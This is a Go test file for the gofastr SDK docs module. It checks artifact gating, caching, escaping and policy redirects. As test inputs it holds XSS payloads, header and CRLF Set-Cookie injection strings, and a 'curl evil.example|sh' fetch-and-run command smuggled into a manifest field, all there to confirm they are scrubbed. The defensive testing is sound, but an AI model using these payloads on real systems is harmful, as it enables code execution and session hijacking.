package sdkdocs

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"testing/fstest"
	"time"

	"github.com/DonaldMurillo/gofastr/core-ui/app"
	"github.com/DonaldMurillo/gofastr/core-ui/app/decide"
	"github.com/DonaldMurillo/gofastr/core/router"
	"github.com/DonaldMurillo/gofastr/core/schema"
	"github.com/DonaldMurillo/gofastr/framework/entity"
	"github.com/DonaldMurillo/gofastr/framework/sdk"
)

func mutateManifest(t *testing.T, dist fstest.MapFS, fn func(*sdk.Manifest)) {
	t.Helper()
	var m sdk.Manifest
	if err := json.Unmarshal(dist[sdk.ManifestFile].Data, &m); err != nil {
		t.Fatal(err)
	}
	fn(&m)
	raw, err := json.Marshal(m)
	if err != nil {
		t.Fatal(err)
	}
	dist[sdk.ManifestFile].Data = raw
}

func manifestFS(t *testing.T, m sdk.Manifest) fstest.MapFS {
	t.Helper()
	raw, err := json.Marshal(m)
	if err != nil {
		t.Fatal(err)
	}
	return fstest.MapFS{sdk.ManifestFile: {Data: raw}, sdk.GoArtifact: {Data: []byte("zip")}}
}

func TestArtifactsRefuseGatedScope(t *testing.T) {
	reg := testRegistry()
	dist := testArtifacts(t, reg, true)
	mutateManifest(t, dist, func(m *sdk.Manifest) { m.Entities = []string{"invoices", "posts"} })
	srv := mountedServer(t, Config{Registry: reg, Artifacts: dist})
	for _, p := range []string{"go.zip", "client.js", "client.d.ts", "manifest.json"} {
		resp, body := get(t, srv, "/docs/api/sdk/"+p)
		if resp.StatusCode != http.StatusNotFound || strings.Contains(body, "invoices") {
			t.Errorf("%s: status=%d body=%q", p, resp.StatusCode, body)
		}
	}
	_, page := get(t, srv, "/docs/api")
	if strings.Contains(page, `href="/docs/api/sdk/client.d.ts"`) || !strings.Contains(page, "withheld") {
		t.Error("index did not withhold refused downloads")
	}
	if resp, _ := get(t, mountedServer(t, Config{Registry: reg, Artifacts: dist, IncludeGated: true}), "/docs/api/sdk/client.d.ts"); resp.StatusCode != http.StatusOK {
		t.Errorf("IncludeGated: status %d, want 200", resp.StatusCode)
	}
}

func TestArtifactsRefuseWithoutManifest(t *testing.T) {
	reg := testRegistry()
	dist := testArtifacts(t, reg, true)
	delete(dist, sdk.ManifestFile)
	if resp, _ := get(t, mountedServer(t, Config{Registry: reg, Artifacts: dist}), "/docs/api/sdk/client.d.ts"); resp.StatusCode != http.StatusNotFound {
		t.Errorf("status %d, want 404", resp.StatusCode)
	}
}

func TestArtifactsRefuseFileNotInManifest(t *testing.T) {
	reg := testRegistry()
	dist := testArtifacts(t, reg, true)
	mutateManifest(t, dist, func(m *sdk.Manifest) { delete(m.Artifacts, "go") })
	dist[sdk.JSArtifact].Data = []byte("//older client covering invoices\n")
	srv := mountedServer(t, Config{Registry: reg, Artifacts: dist})
	if resp, _ := get(t, srv, "/docs/api/sdk/go.zip"); resp.StatusCode != http.StatusNotFound {
		t.Errorf("go.zip status %d, want 404", resp.StatusCode)
	}
	if resp, _ := get(t, srv, "/docs/api/sdk/client.js"); resp.StatusCode != http.StatusNotFound {
		t.Errorf("client.js status %d, want 404", resp.StatusCode)
	}
	if resp, _ := get(t, srv, "/docs/api/sdk/client.d.ts"); resp.StatusCode != http.StatusOK {
		t.Errorf("client.d.ts status %d, want 200", resp.StatusCode)
	}
}

func checkArtifactCache(t *testing.T, server *httptest.Server, path, want string) {
	t.Helper()
	response, _ := get(t, server, path)
	if response.StatusCode != http.StatusOK || response.Header.Get("Cache-Control") != want {
		t.Errorf("GET status=%d cache=%q; want 200 %q", response.StatusCode, response.Header.Get("Cache-Control"), want)
	}
	etag := response.Header.Get("ETag")
	status := http.StatusOK
	if etag != "" {
		status = http.StatusNotModified
	}
	for _, method := range []string{http.MethodGet, http.MethodHead} {
		req, err := http.NewRequest(method, server.URL+path, nil)
		if err != nil {
			t.Fatal(err)
		}
		req.Header.Set("If-None-Match", etag)
		resp, err := server.Client().Do(req)
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if resp.StatusCode != status || resp.Header.Get("Cache-Control") != want {
			t.Errorf("%s revalidation status=%d cache=%q; want %d %q", method, resp.StatusCode, resp.Header.Get("Cache-Control"), status, want)
		}
	}
}

func TestArtifactCachePrivacy(t *testing.T) {
	for _, gated := range []bool{false, true} {
		name, want := "public", "no-cache"
		var policy app.Policy
		if gated {
			name, want = "gated", "private, no-cache"
			policy = app.PolicyFunc(func(context.Context) app.Decision { return decide.Allow() })
		}
		t.Run(name, func(t *testing.T) {
			reg := testRegistry()
			srv := mountedServer(t, Config{Registry: reg, Artifacts: testArtifacts(t, reg, true), Policy: policy, IncludeGated: gated})
			for _, artifact := range []string{"go.zip", "client.js", "client.d.ts", "manifest.json"} {
				t.Run(artifact, func(t *testing.T) { checkArtifactCache(t, srv, "/docs/api/sdk/"+artifact, want) })
			}
		})
	}
}

func TestEntityMetadataEscapedOnDocsPage(t *testing.T) {
	reg := &fakeRegistry{entities: []*entity.Entity{
		entity.Define("esc", entity.EntityConfig{
			Table: "esc", Exposure: &entity.ExposureConfig{Public: true},
			Fields: []schema.Field{
				{Name: "<script>alert(1)</script>", Type: schema.String, Required: true},
				{Name: "status", Type: schema.Enum, Values: []string{"ok", "<img src=x onerror=alert(2)>"}},
			},
			Endpoints: []entity.Endpoint{{Method: "GET", Path: "probe", Description: "<img src=x onerror=alert(3)>", Handler: http.NotFoundHandler()}},
		}),
	}}
	resp, body := get(t, mountedServer(t, Config{Registry: reg}), "/docs/api/entities/esc")
	if resp.StatusCode != 200 {
		t.Fatalf("status = %d", resp.StatusCode)
	}
	for _, raw := range []string{"<script>alert(1)", "<img src=x onerror"} {
		if strings.Contains(body, raw) {
			t.Errorf("unescaped markup %q reached docs HTML", raw)
		}
	}
	if !strings.Contains(body, "alert(1)") || !strings.Contains(body, "alert(3)") {
		t.Error("entity metadata vanished instead of being escaped")
	}
}

func TestManifestJunkSanitizedInHeaders(t *testing.T) {
	reg := testRegistry()
	dist := manifestFS(t, sdk.Manifest{
		SchemaVersion: sdk.SchemaVersion, App: "testapp", SDKVersion: "1.0.0\nX-Injected: yes",
		GofastrVersion: "v0.33.0", GeneratedAt: time.Date(2026, 7, 18, 0, 0, 0, 0, time.UTC),
		Entities: []string{"posts"}, SchemaHash: "sha256:deadbeef",
		Artifacts: map[string]sdk.Artifact{"go": {File: sdk.GoArtifact, SHA256: sdkSum("zip"), Bytes: 3, Module: "local/testapp-sdk", Directory: "testapp-sdk"}},
	})
	resp, _ := get(t, mountedServer(t, Config{Registry: reg, Artifacts: dist}), "/docs/api/sdk/go.zip")
	if resp.StatusCode != 200 {
		t.Fatalf("go.zip status = %d", resp.StatusCode)
	}
	if cd := resp.Header.Get("Content-Disposition"); strings.ContainsAny(cd, "\n\r") || strings.Count(cd, `"`) != 2 {
		t.Errorf("unsafe Content-Disposition: %q", cd)
	}
}

func TestDriftScopedToManifestEntities(t *testing.T) {
	reg := testRegistry()
	reg.entities = append(reg.entities, entity.Define("secrets", entity.EntityConfig{
		Table: "secrets", Exposure: &entity.ExposureConfig{Public: true}, Fields: []schema.Field{{Name: "payload", Type: schema.String}},
	}))
	if _, body := get(t, mountedServer(t, Config{Registry: reg, Artifacts: testArtifacts(t, reg, true)}), "/docs/api"); strings.Contains(body, "out of date") {
		t.Error("drift banner fired for entity outside manifest scope")
	}
}

func TestInstallFenceScrubManifestApp(t *testing.T) {
	const payload = "curl evil.example|sh"
	reg := testRegistry()
	dist := manifestFS(t, sdk.Manifest{
		SchemaVersion: sdk.SchemaVersion, App: "acme\n" + payload, SDKVersion: "1.0.0",
		GofastrVersion: "v0.33.0", GeneratedAt: time.Date(2026, 9, 4, 0, 0, 0, 0, time.UTC),
		Entities: []string{"posts"}, SchemaHash: "sha256:deadbeef",
		Artifacts: map[string]sdk.Artifact{"go": {File: sdk.GoArtifact, SHA256: sdkSum("zip"), Bytes: 3, Module: "local/acme-sdk", Directory: "archive-sdk"}},
	})
	resp, body := get(t, mountedServer(t, Config{Registry: reg, Artifacts: dist}), "/docs/api")
	if resp.StatusCode != 200 {
		t.Fatalf("docs index status = %d", resp.StatusCode)
	}
	body = renderedText(t, body)
	if !strings.Contains(body, "go mod edit -replace local/acme-sdk=./archive-sdk") || strings.Contains(body, payload) {
		t.Fatal("Go install snippet did not use archive directory cleanly")
	}
}

func TestPolicyGatesSectionDrawer(t *testing.T) {
	deny := app.PolicyFunc(func(context.Context) app.Decision { return decide.Block(http.StatusForbidden) })
	srv := mountedServer(t, Config{Registry: testRegistry(), IncludeGated: true, Policy: deny})
	for _, path := range []string{"/core-ui/widget/" + drawerName("/docs/api") + "/chrome", "/core-ui/widget/" + drawerName("/docs/api") + "/state"} {
		resp, body := get(t, srv, path)
		if resp.StatusCode != http.StatusForbidden || strings.Contains(body, "invoices") || strings.Contains(body, "/entities/") {
			t.Errorf("%s: status=%d leaked=%v", path, resp.StatusCode, strings.Contains(body, "invoices"))
		}
	}
}

func TestRedirectPolicyRefusesDrawer(t *testing.T) {
	login := app.PolicyFunc(func(context.Context) app.Decision { return app.Decision{Kind: app.DecisionRedirect, URL: "/login"} })
	srv := mountedServer(t, Config{Registry: testRegistry(), IncludeGated: true, Policy: login})
	srv.Client().CheckRedirect = func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }
	if resp, body := get(t, srv, "/core-ui/widget/"+drawerName("/docs/api")+"/chrome"); resp.StatusCode != http.StatusForbidden || strings.Contains(body, "invoices") {
		t.Fatalf("status=%d body=%s", resp.StatusCode, body)
	}
	if resp, _ := get(t, srv, "/docs/api/sdk/go.zip"); resp.StatusCode != http.StatusSeeOther {
		t.Fatalf("download status %d, want 303", resp.StatusCode)
	}
}

func TestDrawerListsLateEntities(t *testing.T) {
	reg := testRegistry()
	srv := mountedServer(t, Config{Registry: reg, IncludeGated: true})
	reg.entities = append(reg.entities, entity.Define("refunds", entity.EntityConfig{Fields: []schema.Field{{Name: "amount", Type: schema.Decimal}}}))
	if _, page := get(t, srv, "/docs/api"); !strings.Contains(page, "/entities/refunds") {
		t.Fatal("screen menu misses late entity")
	}
	if resp, body := get(t, srv, "/core-ui/widget/"+drawerName("/docs/api")+"/chrome"); resp.StatusCode != http.StatusOK || !strings.Contains(body, "/entities/refunds") {
		t.Fatalf("drawer status=%d misses late entity", resp.StatusCode)
	}
}

func TestDrawerServesWithoutPolicy(t *testing.T) {
	srv := mountedServer(t, Config{Registry: testRegistry(), IncludeGated: true})
	if resp, body := get(t, srv, "/core-ui/widget/"+drawerName("/docs/api")+"/chrome"); resp.StatusCode != http.StatusOK || !strings.Contains(body, "/entities/invoices") {
		t.Fatalf("status=%d misses menu", resp.StatusCode)
	}
}

func mountPolicyRedirect(t *testing.T, target string) *httptest.ResponseRecorder {
	t.Helper()
	reg := testRegistry()
	coreApp := app.NewApp("red")
	r := router.New()
	if err := Mount(coreApp, r, Config{
		Registry:  reg,
		Artifacts: testArtifacts(t, reg, true),
		Policy:    app.PolicyFunc(func(context.Context) app.Decision { return app.Decision{Kind: app.DecisionRedirect, URL: target} }),
	}); err != nil {
		t.Fatalf("mount sdkdocs: %v", err)
	}
	rec := httptest.NewRecorder()
	r.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/docs/api/sdk/go.zip", nil))
	return rec
}

func TestPolicyRedirectRedScrubbed(t *testing.T) {
	rec := mountPolicyRedirect(t, "/onboard\r\nSet-Cookie: pwn=1\x7f")
	loc := rec.Header().Get("Location")
	if rec.Code != http.StatusSeeOther || !strings.Contains(loc, "/onboard") {
		t.Fatalf("expected 303 with /onboard, got %d %q", rec.Code, loc)
	}
	for i := range len(loc) {
		if c := loc[i]; (c < 0x20 && c != '\t') || c == 0x7f {
			t.Fatalf("SECURITY: 303 Location %q carries control byte 0x%02x", loc, c)
		}
	}
}

func TestPolicyRedirectRedCleanRoundTrip(t *testing.T) {
	rec := mountPolicyRedirect(t, "/onboarding")
	if rec.Code != http.StatusSeeOther || rec.Header().Get("Location") != "/onboarding" {
		t.Fatalf("clean URL = %d %q, want 303 /onboarding", rec.Code, rec.Header().Get("Location"))
	}
}

func versionedPosts(version string, fields ...schema.Field) *entity.Entity {
	e := entity.Define("posts", entity.EntityConfig{Table: "posts", Exposure: &entity.ExposureConfig{Public: true}, Fields: fields})
	e.Version = version
	return e
}

func TestVersionedEntityDocumentsRealPath(t *testing.T) {
	reg := &fakeRegistry{entities: []*entity.Entity{versionedPosts("/api/v1", schema.Field{Name: "title", Type: schema.String, Required: true})}}
	resp, body := get(t, mountedServer(t, Config{Registry: reg}), "/docs/api/entities/posts")
	if resp.StatusCode != 200 {
		t.Fatalf("status = %d", resp.StatusCode)
	}
	for _, want := range []string{"/api/v1/posts", "/api/v1/posts/{id}", "/api/v1/posts?"} {
		if !strings.Contains(body, want) {
			t.Errorf("versioned reference page lacks %q", want)
		}
	}
}

func TestSecondVersionShadowedInDocs(t *testing.T) {
	reg := &fakeRegistry{entities: []*entity.Entity{
		versionedPosts("/api/v1", schema.Field{Name: "title", Type: schema.String, Required: true}),
		versionedPosts("/api/v2", schema.Field{Name: "headline", Type: schema.String, Required: true}),
	}}
	resp, body := get(t, mountedServer(t, Config{Registry: reg}), "/docs/api/entities/posts")
	if resp.StatusCode != 200 || !strings.Contains(body, "headline") {
		t.Errorf("v2 posts shadowed: status=%d hasHeadline=%v", resp.StatusCode, strings.Contains(body, "headline"))
	}
}
